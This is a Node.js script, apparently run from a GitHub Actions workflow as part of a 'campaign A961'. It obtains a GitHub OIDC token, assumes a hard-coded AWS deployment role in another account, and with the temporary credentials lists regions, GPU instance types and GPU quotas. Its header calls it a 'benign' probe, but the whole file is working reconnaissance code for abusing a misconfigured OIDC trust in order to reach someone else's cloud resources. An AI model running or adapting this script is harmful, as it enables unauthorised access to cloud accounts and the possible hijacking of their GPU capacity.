#!/usr/bin/env node
// campaign A961 - benign GitHub-OIDC claim + pinned-role trust-condition probe.
// Prints ONLY token metadata (lengths, sha12, iss/aud/sub/event_name/ref/workflow),
// the sts:AssumeRoleWithWebIdentity status/Code/Message and, on HTTP 200, the
// AssumedRoleUser/Expiration/Subject plus a read-only permission/quota census.
// NEVER prints the OIDC JWT or any temporary credential. Exits non-zero after the
// probe so that no later workflow step can run a deployment.
'use strict';
const https = require('https');
const crypto = require('crypto');
const { execFileSync } = require('child_process');

const sha12 = (s) => crypto.createHash('sha256').update(s).digest('hex').slice(0, 12);

function httpGet(url, headers) {
  return new Promise((resolve) => {
    const u = new URL(url);
    https.get({ hostname: u.hostname, path: u.pathname + u.search, headers }, (res) => {
      let d = ''; res.on('data', (c) => (d += c));
      res.on('end', () => resolve({ status: res.statusCode, body: d }));
    }).on('error', (e) => resolve({ status: -1, body: String(e) }));
  });
}

function httpPostForm(url, form) {
  return new Promise((resolve) => {
    const u = new URL(url);
    const body = new URLSearchParams(form).toString();
    const req = https.request({
      hostname: u.hostname, path: u.pathname, method: 'POST',
      headers: { 'Content-Type': 'application/x-www-form-urlencoded', 'Content-Length': Buffer.byteLength(body) },
    }, (res) => { let d = ''; res.on('data', (c) => (d += c)); res.on('end', () => resolve({ status: res.statusCode, body: d })); });
    req.on('error', (e) => resolve({ status: -1, body: String(e) }));
    req.write(body); req.end();
  });
}

(async () => {
  console.log('A961_PROBE_START');
  console.log('A961_EVENT', process.env.GITHUB_EVENT_NAME, 'REPO', process.env.GITHUB_REPOSITORY, 'SHA', process.env.GITHUB_SHA);
  const base = process.env.ACTIONS_ID_TOKEN_REQUEST_URL || '';
  const tok = process.env.ACTIONS_ID_TOKEN_REQUEST_TOKEN || '';
  console.log('A961_OIDC_ENV', Boolean(base), Boolean(tok));
  if (!base || !tok) { console.log('A961_NO_OIDC_ENV'); process.exit(1); }
  const r = await httpGet(base + (base.includes('?') ? '&' : '?') + 'audience=' + encodeURIComponent('sts.amazonaws.com'),
    { Authorization: 'Bearer ' + tok, Accept: 'application/json' });
  console.log('A961_MINT_HTTP', r.status);
  let jwt = null;
  try { jwt = JSON.parse(r.body).value; } catch (e) { console.log('A961_MINT_PARSE_ERR', String(e).slice(0, 120)); }
  if (!jwt) { console.log('A961_MINT_BODY', String(r.body).slice(0, 200)); process.exit(1); }
  console.log('A961_MINT len', jwt.length, 'sha12', sha12(jwt));
  try {
    const p = jwt.split('.')[1];
    const cl = JSON.parse(Buffer.from(p.replace(/-/g, '+').replace(/_/g, '/'), 'base64').toString('utf8'));
    console.log('A961_CLAIMS', JSON.stringify({ iss: cl.iss, aud: cl.aud, sub: cl.sub, event_name: cl.event_name, repository: cl.repository, ref: cl.ref, workflow: cl.workflow }));
  } catch (e) { console.log('A961_CLAIM_DECODE_ERR', String(e).slice(0, 120)); }

  const ROLE = 'arn:aws:iam::488110005556:role/GithubActionsDeploymentRole';
  const sts = await httpPostForm('https://sts.amazonaws.com', {
    Action: 'AssumeRoleWithWebIdentity', Version: '2011-06-15', RoleArn: ROLE,
    RoleSessionName: 'campaign-a961', DurationSeconds: '900', WebIdentityToken: jwt,
  });
  console.log('A961_STS_HTTP', sts.status);
  const grab = (re) => { const m = sts.body.match(re); return m ? m[1] : null; };
  console.log('A961_STS_CODE', grab(/<Code>([^<]*)<\/Code>/));
  console.log('A961_STS_MESSAGE', String(grab(/<Message>([^<]*)<\/Message>/)).slice(0, 300));
  const arn = grab(/<AssumedRoleUser>[\s\S]*?<Arn>([^<]*)<\/Arn>/);
  const exp = grab(/<Expiration>([^<]*)<\/Expiration>/);
  const subj = grab(/<SubjectFromWebIdentityToken>([^<]*)<\/SubjectFromWebIdentityToken>/);
  if (arn) console.log('A961_STS_ASSUMED', arn, 'EXP', exp, 'SUBJ', subj);
  const ak = grab(/<AccessKeyId>([^<]*)<\/AccessKeyId>/);
  const sk = grab(/<SecretAccessKey>([^<]*)<\/SecretAccessKey>/);
  const st = grab(/<SessionToken>([^<]*)<\/SessionToken>/);
  if (sts.status === 200 && ak && sk && st) {
    console.log('A961_TEMP_CREDS len', ak.length, sk.length, st.length, 'sha12', sha12(ak + sk + st));
    const env = Object.assign({}, process.env, { AWS_ACCESS_KEY_ID: ak, AWS_SECRET_ACCESS_KEY: sk, AWS_SESSION_TOKEN: st, AWS_DEFAULT_REGION: 'us-east-1', AWS_PAGER: '' });
    const run = (label, args) => {
      try {
        const out = execFileSync('aws', args, { env, timeout: 60000 }).toString().trim();
        console.log('A961_' + label, out.replace(/\s+/g, ' ').slice(0, 600));
      } catch (e) { console.log('A961_' + label + '_ERR', String(e.message || e).replace(/\s+/g, ' ').slice(0, 300)); }
    };
    run('CALLER', ['sts', 'get-caller-identity', '--output', 'json']);
    run('REGIONS', ['ec2', 'describe-regions', '--query', 'Regions[].RegionName', '--output', 'text']);
    run('INSTANCE_TYPES', ['ec2', 'describe-instance-types', '--instance-type-names', 'g4dn.xlarge', 'g5.xlarge', 'g6.xlarge', 'p3.2xlarge', '--query', 'InstanceTypes[].InstanceType', '--output', 'text']);
    run('QUOTA_GVT', ['service-quotas', 'list-service-quotas', '--service-code', 'ec2', '--query', 'Quotas[?contains(QuotaName, `G and VT`)].{N:QuotaName,V:Value}', '--output', 'text']);
  }
  console.log('A961_PROBE_END');
  process.exit(1);
})();
